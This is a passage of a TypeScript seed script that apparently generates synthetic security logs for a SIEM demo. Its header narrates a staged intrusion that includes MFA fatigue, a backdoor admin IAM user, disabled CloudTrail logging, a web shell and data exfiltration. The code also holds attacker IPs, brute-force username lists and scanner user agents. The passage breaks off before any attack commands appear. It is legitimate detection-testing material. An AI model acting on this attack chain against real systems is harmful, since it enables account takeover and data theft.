/**
 * Demo data for Cloud SIEM, used by `pnpm demo` (seed) and scripts/dev-siem.ts (seedSiem).
 *
 * Six days of ordinary Okta, AWS CloudTrail, sshd/sudo/auditd, nginx, Kubernetes audit and DNS logs for
 * Acme; seven incidents from earlier in the week that the team already triaged (replayed through the real
 * detection engine, so their signals and timelines look like the engine raised them at the time); and an
 * attack in progress:
 *
 *   -50 min  an SSH botnet guesses the ubuntu password on bastion-1, adds a sudo user and an SSH key
 *   -47 min  password spraying against Okta, then MFA fatigue until Katherine approves a push
 *   -26 min  the attacker opens the AWS console as Katherine from Romania, explores (AccessDenied on
 *            everything), switches to AcmeAdmin, creates a backdoor IAM user with an access key and
 *            AdministratorAccess, opens SSH to the world and stops CloudTrail logging
 *   -15 min  gobuster and sqlmap against the storefront, a web shell upload, a reverse shell, a crypto
 *            miner and 256 MB of customer data leaving web-2
 *
 * Threat intel lists, the paging setup (Security service and on-call policy), a suppression for an
 * authorised pentest and a custom rule are created through the API, as a user would. The live feed keeps
 * normal traffic flowing (plus an SSH or scanner burst every hour), and 45 seconds after start the team
 * starts triaging: Grace takes the Okta takeover, Alan explains his kubectl exec.
 *
 * Addresses come from documentation and benchmark ranges (RFC 5737, 198.18.0.0/15); Acme names end in .example.
 */
import { and, desc, eq, gt, gte, inArray, lte, sql } from 'drizzle-orm';
import { siemRules, siemSignalEvents, siemSignals } from '../src/db/schema';
import type { Ctx } from '../src/engine/context';
import { errorMessage } from '../src/lib/util';
import { runRuleNow } from '../src/security/siem/engine';
import { forwardAuditLog } from '../src/security/siem/forwarder';
import { ensureBuiltinRules } from '../src/security/siem/rules';
import { updateSignal, type SignalPatch } from '../src/security/siem/signals';
import { clearRuleState } from '../src/security/siem/state';
import { writeLogs } from '../src/telemetry/logs/store';
import type { LogInput } from '../src/telemetry/types';
import type { DemoPillar, DemoSeed } from './demo-kit';
import type { DemoApi } from './demo-observability';

type Json = Record<string, any>;
type PersonKey = 'ada' | 'grace' | 'alan' | 'katherine';

export interface SiemSeedKit {
  ctx: Ctx;
  /** Signed in as an admin; paths without /api/ get the /api/v1 prefix. */
  api: DemoApi;
  /** The Opsvorn users who triage signals. */
  people: Record<PersonKey, { id: string }>;
  /** Notification channel for high-severity signals (also paged by the Security on-call policy). */
  opsChannelId?: string | null;
  log(message: string): void;
}

export interface SiemSeedResult {
  /** Banner line and live feed; undefined when seeding failed. */
  pillar?: DemoPillar;
  /** Logs written. */
  logs: number;
}

export async function seedSiem(kit: SiemSeedKit): Promise<SiemSeedResult> {
  try {
    return await seedAll(kit);
  } catch (err) {
    kit.log(`Cloud SIEM demo data failed: ${errorMessage(err)}`);
    return { logs: 0 };
  }
}

export const seed: DemoSeed = async (kit) =>
  (
    await seedSiem({
      ctx: kit.ctx,
      api: kit.api,
      people: kit.story.people,
      opsChannelId: kit.story.opsChannelId,
      log: (message) => kit.log(message),
    })
  ).pillar;

const SEC = 1000;
const MIN = 60 * SEC;
const HOUR = 60 * MIN;
const DAY = 24 * HOUR;
const FEED = 'Acme threat feed';
const ACCOUNT = '123456789012';
const REGION = 'us-east-1';
const CLUSTER = 'prod-us-east-1';
const SHOP = 'www.acme-shop.example';
const LOG_SLICE = 2000;

// ------------------------------------------------------------------------------------- randomness

function mulberry32(seed: number): () => number {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

let rand = mulberry32(20261214);
const int = (min: number, max: number) => min + Math.floor(rand() * (max - min + 1));
const chance = (p: number) => rand() < p;
const pick = <T>(list: readonly T[]): T => list[Math.floor(rand() * list.length)];

function sample<T>(list: readonly T[], n: number): T[] {
  const copy = [...list];
  for (let i = copy.length - 1; i > 0; i--) {
    const j = Math.floor(rand() * (i + 1));
    [copy[i], copy[j]] = [copy[j], copy[i]];
  }
  return copy.slice(0, n);
}

const HEX = '0123456789abcdef';
const MIXED = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
const UPPER = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
const BASE58 = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
const chars = (n: number, alphabet: string, next = rand) => Array.from({ length: n }, () => alphabet[Math.floor(next() * alphabet.length)]).join('');
const hex = (n: number) => chars(n, HEX);
const rid = (n: number) => chars(n, MIXED);
const uuid = () => `${hex(8)}-${hex(4)}-4${hex(3)}-${pick(['8', '9', 'a', 'b'])}${hex(3)}-${hex(12)}`;

/** A stable id for a name: the same on every run. */
function idOf(name: string, n: number, alphabet = MIXED): string {
  let h = 0x811c9dc5;
  for (let i = 0; i < name.length; i++) h = Math.imul(h ^ name.charCodeAt(i), 0x01000193);
  return chars(n, alphabet, mulberry32(h));
}

const iso = (t: number) => new Date(t).toISOString();
const awsTime = (t: number) => iso(t).replace(/\.\d{3}Z$/, 'Z');
const two = (n: number) => String(n).padStart(2, '0');
const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];

function nginxTime(t: number): string {
  const d = new Date(t);
  return `${two(d.getUTCDate())}/${MONTHS[d.getUTCMonth()]}/${d.getUTCFullYear()}:${two(d.getUTCHours())}:${two(d.getUTCMinutes())}:${two(d.getUTCSeconds())} +0000`;
}

// ------------------------------------------------------------------------------------- log book

interface Entry {
  t: number;
  source: string;
  service: string;
  host?: string;
  message: string;
  level?: 'warn' | 'error';
  attributes: Json;
  tags?: Record<string, string>;
}

class Book {
  readonly logs: LogInput[] = [];

  add(e: Entry): void {
    this.logs.push({
      timestamp: Math.round(e.t),
      status: e.level ?? 'info',
      message: e.message,
      service: e.service,
      host: e.host ?? null,
      source: e.source,
      env: 'production',
      attributes: e.attributes,
      tags: e.tags ?? {},
    });
  }
}

// ------------------------------------------------------------------------------------- places and people

interface Place {
  city: string;
  state: string;
  country: string;
  iso: string;
  postalCode: string;
  lat: number;
  lon: number;
  isp: string;
  asn: number;
  domain: string;
}

const LONDON: Place = { city: 'London', state: 'England', country: 'United Kingdom', iso: 'GB', postalCode: 'EC1A', lat: 51.5072, lon: -0.1276, isp: 'Thames Broadband Ltd', asn: 64496, domain: 'thames-broadband.example' };
const NEW_YORK: Place = { city: 'New York', state: 'New York', country: 'United States', iso: 'US', postalCode: '10001', lat: 40.7128, lon: -74.006, isp: 'Hudson Fiber', asn: 64497, domain: 'hudson-fiber.example' };
const CHICAGO: Place = { city: 'Chicago', state: 'Illinois', country: 'United States', iso: 'US', postalCode: '60601', lat: 41.8781, lon: -87.6298, isp: 'Acme Corporation', asn: 64498, domain: 'acme.example' };
const BUCHAREST: Place = { city: 'Bucharest', state: 'Bucuresti', country: 'Romania', iso: 'RO', postalCode: '010011', lat: 44.4268, lon: 26.1025, isp: 'Carpathia Hosting SRL', asn: 64499, domain: 'carpathia-hosting.example' };
const AMSTERDAM: Place = { city: 'Amsterdam', state: 'North Holland', country: 'Netherlands', iso: 'NL', postalCode: '1012', lat: 52.3676, lon: 4.9041, isp: 'Polder Transit BV', asn: 64500, domain: 'polder-transit.example' };
const ASHBURN: Place = { city: 'Ashburn', state: 'Virginia', country: 'United States', iso: 'US', postalCode: '20147', lat: 39.0438, lon: -77.4874, isp: 'CI runners', asn: 64501, domain: 'ci-runners.example' };

const OFFICE = '198.51.100.10';
const ADA_HOME = '198.51.100.31';
const GRACE_HOME = '198.51.100.32';
const ALAN_HOME = '198.51.100.33';
/** The account takeover: Okta spraying, MFA fatigue, AWS. */
const ATTACKER = '203.0.113.77';
const SSH_BOT = '198.51.100.66';
/** Scans the storefront through Tor and drives the web shell. */
const WEB_ATTACKER = '192.0.2.45';
const C2 = '192.0.2.80';
/** Redline Security, the pentest firm (suppressed). */
const PENTEST = '198.51.100.200';
const CI_RUNNER = '10.0.1.20';
const H3_BOT = '198.51.100.27';
const H7_SPRAYER = '198.51.100.171';
const LIVE_NOISE = ['203.0.113.12', '203.0.113.64', '203.0.113.93', '203.0.113.118', '203.0.113.186', '203.0.113.214'];
const NOISE = ['203.0.113.5', '203.0.113.19', '203.0.113.33', '203.0.113.41', '203.0.113.58', '203.0.113.102', '203.0.113.147', '203.0.113.163', '203.0.113.201', '203.0.113.233'];

const PLACES = new Map<string, Place>([
  [OFFICE, CHICAGO],
  [ADA_HOME, LONDON],
  [GRACE_HOME, NEW_YORK],
  [ALAN_HOME, LONDON],
  [ATTACKER, BUCHAREST],
  [H7_SPRAYER, AMSTERDAM],
]);

function placeOf(ip: string): Place | null {
  if (ip.startsWith('198.19.40.')) return ASHBURN;
  return PLACES.get(ip) ?? null;
}

/** Storefront visitors (set when seeding). */
let visitors: string[] = [];

interface Host {
  name: string;
  ip: string;
  instance: string;
  role: 'bastion' | 'web' | 'batch';
}

const BASTION: Host = { name: 'bastion-1', ip: '10.0.1.10', instance: 'i-0a1b2c3d4e5f60718', role: 'bastion' };
const WEB1: Host = { name: 'web-1', ip: '10.0.2.11', instance: 'i-0b2c3d4e5f6071829', role: 'web' };
const WEB2: Host = { name: 'web-2', ip: '10.0.2.12', instance: 'i-0c3d4e5f607182930', role: 'web' };
const WEB3: Host = { name: 'web-3', ip: '10.0.2.13', instance: 'i-0d4e5f60718293041', role: 'web' };
const BATCH: Host = { name: 'batch-2', ip: '10.0.3.22', instance: 'i-0e5f6071829304152', role: 'batch' };
const WEBS = [WEB1, WEB2, WEB3];
const HOSTS = [BASTION, ...WEBS, BATCH];

interface Agent {
  raw: string;
  os: string;
  browser: string;
  device: string;
}

const UA = {
  macChrome: { raw: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', os: 'Mac OS X', browser: 'CHROME', device: 'Computer' },
  macSafari: { raw: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15', os: 'Mac OS X', browser: 'SAFARI', device: 'Computer' },
  linuxFirefox: { raw: 'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0', os: 'Linux', browser: 'FIREFOX', device: 'Computer' },
  winEdge: { raw: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0', os: 'Windows 10', browser: 'EDGE', device: 'Computer' },
  kali: { raw: 'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0', os: 'Linux', browser: 'FIREFOX', device: 'Computer' },
  python: { raw: 'python-requests/2.32.3', os: 'Unknown', browser: 'UNKNOWN', device: 'Unknown' },
} satisfies Record<string, Agent>;

const VISITOR_UAS = [
  UA.macChrome.raw,
  UA.macSafari.raw,
  UA.winEdge.raw,
  UA.linuxFirefox.raw,
  'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (Linux; Android 15; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
];
const NUCLEI = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0 Safari/537.36 (Nuclei - github.com/projectdiscovery/nuclei)';
const GOBUSTER = 'gobuster/3.6';
const SQLMAP = 'sqlmap/1.8.11#stable (https://sqlmap.org)';
const CURL = 'curl/8.5.0';
const CONSOLE_UA = 'AWS Internal';

const cli = (cmd: string, distro = 'kali.2024', os = 'linux#6.11.2-amd64') =>
  `aws-cli/2.22.4 md/awscrt#0.22.0 ua/2.0 os/${os} md/arch#x86_64 lang/python#3.12.6 md/pyimpl#CPython cfg/retry-mode#standard md/installer#exe md/distrib#${distro} md/prompt#off md/command#${cmd}`;
const runnerCli = (cmd: string) => cli(cmd, 'ubuntu.24', 'linux#6.8.0-1017-azure');

interface Staff {
  name: string;
  login: string;
  oktaId: string;
  ip: string;
  place: Place;
  /** UTC offset in hours. */
  tz: number;
  ua: Agent;
}

function staff(name: string, ip: string, place: Place, tz: number, ua: Agent): Staff {
  const login = `${name.toLowerCase().replace(/ /g, '.')}@acme.example`;
  return { name, login, oktaId: `00u${idOf(login, 17)}`, ip, place, tz, ua };
}

const ADA = staff('Ada Lovelace', ADA_HOME, LONDON, 0, UA.macChrome);
const GRACE = staff('Grace Hopper', GRACE_HOME, NEW_YORK, -5, UA.macSafari);
const ALAN = staff('Alan Turing', ALAN_HOME, LONDON, 0, UA.linuxFirefox);
const KATHERINE = staff('Katherine Johnson', OFFICE, CHICAGO, -6, UA.winEdge);
const OFFICE_STAFF = [
  'Charles Babbage',
  'Hedy Lamarr',
  'Claude Shannon',
  'Dorothy Vaughan',
  'Mary Jackson',
  'John Backus',
  'Jean Bartik',
  'Edsger Dijkstra',
  'Frances Allen',
  'Dennis Ritchie',
].map((name, i) => staff(name, OFFICE, CHICAGO, -6, i % 2 ? UA.macChrome : UA.winEdge));
const STAFF = [ADA, GRACE, ALAN, KATHERINE, ...OFFICE_STAFF];
const SPRAY_TARGETS: Array<Staff | string> = [...OFFICE_STAFF, KATHERINE, GRACE, ALAN, 'admin@acme.example', 'it@acme.example', 'jenkins@acme.example', 'test@acme.example'];

// ------------------------------------------------------------------------------------- Okta

const SSO_APPS = ['Slack', 'Google Workspace', 'Jira Software Cloud', 'GitHub Enterprise Cloud'];
const AWS_APP = 'AWS Account Federation';
const OKTA_URIS: Record<string, string> = {
  'user.session.start': '/idp/idx/identify',
  'system.push.send_factor_verify_push': '/idp/idx/challenge',
  'user.mfa.okta_verify.deny_push': '/idp/idx/authenticators/poll',
  'user.authentication.auth_via_mfa': '/idp/idx/challenge/answer',
  'user.authentication.sso': '/app/sso/saml',
};
const appTarget = (label: string): Json => ({ id: `0oa${idOf(label, 17)}`, type: 'AppInstance', alternateId: label, displayName: label });
const oktaSession = () => `102${rid(22)}`;

interface OktaEvent {
  t: number;
  who: Staff | string;
  ip: string;
  ua: Agent;
  type: string;
  display: string;
  result: 'SUCCESS' | 'FAILURE';
  reason?: string;
  target?: Json[];
  session?: string;
  debug?: Json;
}

function okta(book: Book, e: OktaEvent): void {
  const person = typeof e.who === 'string' ? null : e.who;
  const login = typeof e.who === 'string' ? e.who : e.who.login;
  const place = placeOf(e.ip);
  const failed = e.result === 'FAILURE';
  book.add({
    t: e.t,
    source: 'okta',
    service: 'okta',
    message: `${e.display}: ${login}${failed ? ` (FAILURE: ${e.reason ?? 'unknown'})` : ''}`,
    level: failed ? 'warn' : undefined,
    attributes: {
      uuid: uuid(),
      published: iso(e.t),
      eventType: e.type,
      version: '0',
      severity: failed ? 'WARN' : 'INFO',
      displayMessage: e.display,
      actor: { id: person?.oktaId ?? 'unknown', type: 'User', alternateId: login, displayName: person?.name ?? 'unknown' },
      client: {
        userAgent: { rawUserAgent: e.ua.raw, os: e.ua.os, browser: e.ua.browser },
        zone: e.ip === OFFICE ? 'Acme offices' : 'null',
        device: e.ua.device,
        ipAddress: e.ip,
        geographicalContext: place
          ? { city: place.city, state: place.state, country: place.country, postalCode: place.postalCode, geolocation: { lat: place.lat, lon: place.lon } }
          : null,
      },
      outcome: { result: e.result, reason: e.reason ?? null },
      target: e.target ?? [],
      transaction: { type: 'WEB', id: rid(27) },
      authenticationContext: { authenticationStep: 0, externalSessionId: e.session ?? 'unknown' },
      securityContext: place
        ? { asNumber: place.asn, asOrg: place.isp, isp: place.isp, domain: place.domain, isProxy: false }
        : { asNumber: null, asOrg: null, isp: null, domain: null, isProxy: null },
      debugContext: {
        debugData: { requestId: rid(27), requestUri: OKTA_URIS[e.type] ?? '/', threatSuspected: String(e.ip === ATTACKER || e.ip === H7_SPRAYER), ...e.debug },
      },
      usr: person ? { id: person.oktaId, email: login, name: person.name } : { email: login },
      network: { client: { ip: e.ip } },
    },
  });
}

interface SignIn {
  ip?: string;
  ua?: Agent;
  apps?: string[];
  failFirst?: boolean;
  /** Push, MFA and first SSO offsets from the sign-in (ms). */
  offsets?: [number, number, number];
}

/** A normal sign-in: password, Okta Verify push, then single sign-on to a few apps. */
function oktaSignIn(book: Book, s: Staff, t: number, o: SignIn = {}): void {
  const base = { who: s, ip: o.ip ?? s.ip, ua: o.ua ?? s.ua };
  const session = oktaSession();
  if (o.failFirst) {
    okta(book, { ...base, t: t - int(15, 60) * SEC, type: 'user.session.start', display: 'User login to Okta', result: 'FAILURE', reason: 'INVALID_CREDENTIALS' });
  }
  const [push, mfa, sso] = o.offsets ?? [3 * SEC, int(10, 20) * SEC, int(30, 90) * SEC];
  okta(book, { ...base, t, type: 'user.session.start', display: 'User login to Okta', result: 'SUCCESS', session });
  okta(book, { ...base, t: t + push, type: 'system.push.send_factor_verify_push', display: 'Push notification sent for verification', result: 'SUCCESS', session });
  okta(book, {
    ...base,
    t: t + mfa,
    type: 'user.authentication.auth_via_mfa',
    display: 'Authentication of user via MFA',
    result: 'SUCCESS',
    session,
    debug: { factor: 'OKTA_VERIFY_PUSH' },
  });
  (o.apps ?? sample(SSO_APPS, int(1, 3))).forEach((app, i) => {
    okta(book, {
      ...base,
      t: t + sso + i * int(20, 60) * SEC,
      type: 'user.authentication.sso',
      display: 'User single sign on to app',
      result: 'SUCCESS',
      session,
      target: [appTarget(app)],
    });
  });
}

// ------------------------------------------------------------------------------------- AWS CloudTrail

const SAML_PROVIDER = `arn:aws:iam::${ACCOUNT}:saml-provider/Okta`;
const TRAIL_ARN = `arn:aws:cloudtrail:${REGION}:${ACCOUNT}:trail/acme-org-trail`;
const GITHUB_REPO = 'repo:acme/shop:ref:refs/heads/main';
const CONSOLE_URL = 'https://console.aws.amazon.com/console/home?region=us-east-1';

function assumedRole(role: string, session: string, since: number, mfa: boolean): Json {
  const roleId = `AROA${idOf(role, 16, UPPER)}`;
  return {
    type: 'AssumedRole',
    principalId: `${roleId}:${session}`,
    arn: `arn:aws:sts::${ACCOUNT}:assumed-role/${role}/${session}`,
    accountId: ACCOUNT,
    accessKeyId: `ASIA${idOf(`${role}/${session}/${since}`, 16, UPPER)}`,
    sessionContext: {
      sessionIssuer: { type: 'Role', principalId: roleId, arn: `arn:aws:iam::${ACCOUNT}:role/${role}`, accountId: ACCOUNT, userName: role },
      attributes: { creationDate: awsTime(since), mfaAuthenticated: String(mfa) },
    },
  };
}

function iamUser(name: string): Json {
  return { type: 'IAMUser', principalId: `AIDA${idOf(name, 16, UPPER)}`, arn: `arn:aws:iam::${ACCOUNT}:user/${name}`, accountId: ACCOUNT, userName: name };
}

const samlUser = (email: string): Json => ({ type: 'SAMLUser', principalId: `${idOf('okta-saml', 28, UPPER)}:${email}`, userName: email, identityProvider: idOf('okta-idp', 28, UPPER) });
const githubUser = (): Json => ({
  type: 'WebIdentityUser',
  principalId: `token.actions.githubusercontent.com:sts.amazonaws.com:${GITHUB_REPO}`,
  userName: GITHUB_REPO,
  identityProvider: 'token.actions.githubusercontent.com',
});
const LEGACY = iamUser('reporting-legacy');

const deny = (code: string, arn: string, action: string, resource: string): [string, string] => [
  code,
  `User: ${arn} is not authorized to perform: ${action} on resource: ${resource} because no identity-based policy allows the ${action} action`,
];

interface TrailEvent {
  t: number;
  who: Json;
  /** Service prefix of the event source: iam, sts, signin, ec2... */
  source: string;
  name: string;
  ip: string;
  ua: string;
  req?: Json | null;
  resp?: Json | null;
  error?: [string, string];
  readOnly?: boolean;
  /** The person behind the call (usr.email). */
  email?: string;
  extra?: Json;
  type?: string;
}

function trail(book: Book, e: TrailEvent): void {
  const place = placeOf(e.ip);
  const arn = typeof e.who.arn === 'string' ? e.who.arn : '';
  const principal = arn ? arn.replace(/^arn:aws:[a-z]+::\d+:/, '') : String(e.who.userName ?? e.who.principalId);
  const login = e.name === 'ConsoleLogin' ? String(e.resp?.ConsoleLogin ?? '') : '';
  book.add({
    t: e.t,
    source: 'cloudtrail',
    service: 'cloudtrail',
    message: `${e.name} by ${principal} from ${e.ip}${login ? `: ${login}` : e.error ? `: ${e.error[0]}` : ''}`,
    level: e.error || login === 'Failure' ? 'warn' : undefined,
    tags: { account: ACCOUNT, region: REGION },
    attributes: {
      eventVersion: '1.10',
      userIdentity: e.who,
      eventTime: awsTime(e.t),
      eventSource: `${e.source}.amazonaws.com`,
      eventName: e.name,
      awsRegion: REGION,
      sourceIPAddress: e.ip,
      userAgent: e.ua,
      ...(e.error ? { errorCode: e.error[0], errorMessage: e.error[1] } : {}),
      requestParameters: e.req ?? null,
      responseElements: e.resp ?? null,
      requestID: uuid(),
      eventID: uuid(),
      readOnly: e.readOnly ?? /^(Get|List|Describe|Lookup)/.test(e.name),
      eventType: e.type ?? 'AwsApiCall',
      managementEvent: true,
      recipientAccountId: ACCOUNT,
      eventCategory: 'Management',
      ...e.extra,
      network: { client: place ? { ip: e.ip, geoip: { country: { iso_code: place.iso, name: place.country }, city_name: place.city } } : { ip: e.ip } },
      ...(e.email ? { usr: { email: e.email } } : {}),
    },
  });
}

const CONSOLE_READS: Array<[string, string]> = [
  ['ec2', 'DescribeInstances'],
  ['monitoring', 'GetMetricData'],
  ['s3', 'ListBuckets'],
  ['rds', 'DescribeDBInstances'],
  ['eks', 'DescribeCluster'],
  ['logs', 'FilterLogEvents'],
  ['elasticloadbalancing', 'DescribeLoadBalancers'],
  ['ce', 'GetCostAndUsage'],
];

interface ConsoleOpts {
  t: number;
  person: Staff;
  role: string;
  ip?: string;
  ua?: string;
  reads?: number;
  deniedListRoles?: boolean;
}

/** Okta to AWS federation: AssumeRoleWithSAML, ConsoleLogin and a few console reads. Returns the role session. */
function consoleSession(book: Book, o: ConsoleOpts): Json {
  const ip = o.ip ?? o.person.ip;
  const ua = o.ua ?? o.person.ua.raw;
  const email = o.person.login;
  const who = assumedRole(o.role, email, o.t, false);
  trail(book, {
    t: o.t,
    who: samlUser(email),
    source: 'sts',
    name: 'AssumeRoleWithSAML',
    ip,
    ua,
    readOnly: true,
    email,
    req: { roleArn: `arn:aws:iam::${ACCOUNT}:role/${o.role}`, principalArn: SAML_PROVIDER, durationSeconds: 3600 },
    resp: {
      credentials: { accessKeyId: who.accessKeyId, expiration: awsTime(o.t + HOUR) },
      assumedRoleUser: { assumedRoleId: who.principalId, arn: who.arn },
      subject: email,
      subjectType: 'persistent',
      audience: 'https://signin.aws.amazon.com/saml',
    },
  });
  trail(book, {
    t: o.t + 4 * SEC,
    who,
    source: 'signin',
    name: 'ConsoleLogin',
    ip,
    ua,
    type: 'AwsConsoleSignIn',
    readOnly: false,
    email,
    resp: { ConsoleLogin: 'Success' },
    extra: { additionalEventData: { LoginTo: CONSOLE_URL, MobileVersion: 'No', MFAUsed: 'No', SamlProviderArn: SAML_PROVIDER } },
  });
  let t = o.t + 20 * SEC;
  for (const [source, name] of sample(CONSOLE_READS, o.reads ?? int(2, 4))) {
    trail(book, { t, who, source, name, ip, ua: CONSOLE_UA, email });
    t += int(15, 90) * SEC;
  }
  if (o.deniedListRoles) {
    trail(book, { t, who, source: 'iam', name: 'ListRoles', ip, ua: CONSOLE_UA, email, error: deny('AccessDenied', who.arn, 'iam:ListRoles', `arn:aws:iam::${ACCOUNT}:role/`) });
  }
  return who;
}

/** GitHub Actions pushes an image and looks up the cluster (OIDC federation). */
function githubDeploy(book: Book, t: number): void {
  const ip = `198.19.40.${int(2, 250)}`;
  const who = assumedRole('github-actions-deploy', 'GitHubActions', t, false);
  trail(book, {
    t,
    who: githubUser(),
    source: 'sts',
    name: 'AssumeRoleWithWebIdentity',
    ip,
    ua: 'aws-sdk-nodejs/3.682.0 linux/v20.18.0 configure-aws-credentials-for-github-actions',
    readOnly: true,
    req: { roleArn: `arn:aws:iam::${ACCOUNT}:role/github-actions-deploy`, roleSessionName: 'GitHubActions', durationSeconds: 3600 },
    resp: {
      assumedRoleUser: { assumedRoleId: who.principalId, arn: who.arn },
      provider: `arn:aws:iam::${ACCOUNT}:oidc-provider/token.actions.githubusercontent.com`,
      audience: 'sts.amazonaws.com',
    },
  });
  trail(book, { t: t + 3 * SEC, who, source: 'ecr', name: 'GetAuthorizationToken', ip, ua: runnerCli('ecr.get-login-password'), readOnly: true });
  trail(book, { t: t + int(40, 90) * SEC, who, source: 'ecr', name: 'PutImage', ip, ua: runnerCli('ecr.put-image'), req: { repositoryName: 'acme-shop', imageTag: hex(12), registryId: ACCOUNT } });
  trail(book, { t: t + int(100, 150) * SEC, who, source: 'eks', name: 'DescribeCluster', ip, ua: runnerCli('eks.describe-cluster'), readOnly: true, req: { name: CLUSTER } });
}

/** reporting-legacy: an IAM user with a console password (no MFA) that finance uses for the month-end report. */
function legacyReport(book: Book, t: number): void {
  trail(book, {
    t,
    who: LEGACY,
    source: 'signin',
    name: 'ConsoleLogin',
    ip: OFFICE,
    ua: UA.winEdge.raw,
    type: 'AwsConsoleSignIn',
    readOnly: false,
    resp: { ConsoleLogin: 'Success' },
    extra: { additionalEventData: { LoginTo: CONSOLE_URL, MobileVersion: 'No', MFAUsed: 'No' } },
  });
  trail(book, {
    t: t + 40 * SEC,
    who: LEGACY,
    source: 'athena',
    name: 'StartQueryExecution',
    ip: OFFICE,
    ua: CONSOLE_UA,
    req: { queryString: 'SELECT region, sum(total) FROM finance.orders_monthly GROUP BY 1', workGroup: 'finance' },
  });
  trail(book, { t: t + 95 * SEC, who: LEGACY, source: 'athena', name: 'GetQueryResults', ip: OFFICE, ua: CONSOLE_UA, req: { queryExecutionId: uuid() } });
}

// ------------------------------------------------------------------------------------- Linux

const KNOWN_USERS = ['root', 'ubuntu', 'deploy', 'ada', 'grace', 'www-data'];
const BOT_USERS = ['root', 'admin', 'test', 'oracle', 'postgres', 'user', 'git', 'ubuntu', 'ftpuser', 'pi', 'support', 'guest'];
const cloud = (h: Host) => ({ instance: { id: h.instance } });

function sshd(book: Book, o: { t: number; host: Host; ip: string; user: string; ok: boolean; method?: 'password' | 'publickey' }): void {
  const port = int(32768, 60999);
  const method = o.method ?? 'password';
  const invalid = !o.ok && !KNOWN_USERS.includes(o.user);
  book.add({
    t: o.t,
    source: 'sshd',
    service: 'sshd',
    host: o.host.name,
    message: o.ok
      ? `Accepted ${method} for ${o.user} from ${o.ip} port ${port} ssh2`
      : `Failed password for ${invalid ? 'invalid user ' : ''}${o.user} from ${o.ip} port ${port} ssh2`,
    level: o.ok ? undefined : 'warn',
    attributes: {
      evt: { name: 'authentication', outcome: o.ok ? 'success' : 'failure' },
      network: { client: { ip: o.ip, port } },
      usr: { name: o.user },
      ssh: { method },
      process: { name: 'sshd', pid: int(1000, 65000) },
      cloud: cloud(o.host),
    },
  });
}

function sudo(book: Book, o: { t: number; host: Host; user: string; command: string; tty?: string; pwd?: string }): void {
  const tty = o.tty ?? `pts/${int(0, 3)}`;
  const pwd = o.pwd ?? `/home/${o.user}`;
  book.add({
    t: o.t,
    source: 'sudo',
    service: 'sudo',
    host: o.host.name,
    message: `${o.user} : TTY=${tty} ; PWD=${pwd} ; USER=root ; COMMAND=${o.command}`,
    attributes: {
      evt: { name: 'sudo', outcome: 'success' },
      usr: { name: o.user, target: 'root' },
      process: { name: 'sudo', command_line: o.command, pid: int(1000, 65000) },
      cloud: cloud(o.host),
    },
  });
}

interface Proc {
  t: number;
  host: Host;
  user: string;
  name: string;
  cmd: string;
  exe: string;
  parent: string;
  dest?: [string, number];
}

/** An auditd process start. */
function proc(book: Book, p: Proc): void {
  const pid = int(2000, 99999);
  book.add({
    t: p.t,
    source: 'auditd',
    service: 'auditd',
    host: p.host.name,
    message: `Process ${p.name} (PID: ${pid}) by user ${p.user} STARTED`,
    attributes: {
      evt: { name: 'process_start', outcome: 'success' },
      process: { name: p.name, command_line: p.cmd, executable: p.exe, pid, parent_name: p.parent },
      usr: { name: p.user },
      ...(p.dest ? { network: { destination: { ip: p.dest[0], port: p.dest[1] } } } : {}),
      cloud: cloud(p.host),
    },
  });
}

function auditFile(book: Book, o: { t: number; host: Host; user: string; path: string; process: string }): void {
  book.add({
    t: o.t,
    source: 'auditd',
    service: 'auditd',
    host: o.host.name,
    message: `File ${o.path} written by ${o.process} as ${o.user}`,
    attributes: {
      evt: { name: 'file_write', outcome: 'success' },
      file: { path: o.path },
      usr: { name: o.user },
      process: { name: o.process },
      cloud: cloud(o.host),
    },
  });
}

/** Scheduled work that auditd records on every host. */
function job(book: Book, t: number, h: Host): void {
  if (h.role === 'bastion') {
    proc(book, { t, host: h, user: 'root', name: 'logrotate', cmd: '/usr/sbin/logrotate /etc/logrotate.conf', exe: '/usr/sbin/logrotate', parent: 'cron' });
  } else if (h.role === 'web') {
    proc(book, { t, host: h, user: 'www-data', name: 'php8.2', cmd: '/usr/bin/php8.2 /var/www/acme-shop/cron.php schedule:run', exe: '/usr/bin/php8.2', parent: 'cron' });
  } else {
    proc(book, { t, host: h, user: 'batch', name: 'python3', cmd: '/usr/bin/python3 /opt/acme/jobs/reconcile_orders.py --since 2h', exe: '/usr/bin/python3.12', parent: 'cron' });
  }
}

/** A release: CI logs in to the bastion, runs Ansible, which reloads PHP on every web host. */
function deploy(book: Book, t: number): void {
  const release = hex(7);
  sshd(book, { t, host: BASTION, ip: CI_RUNNER, user: 'deploy', ok: true, method: 'publickey' });
  sudo(book, { t: t + 5 * SEC, host: BASTION, user: 'deploy', command: `/usr/local/bin/acme-deploy --release ${release}` });
  proc(book, {
    t: t + 8 * SEC,
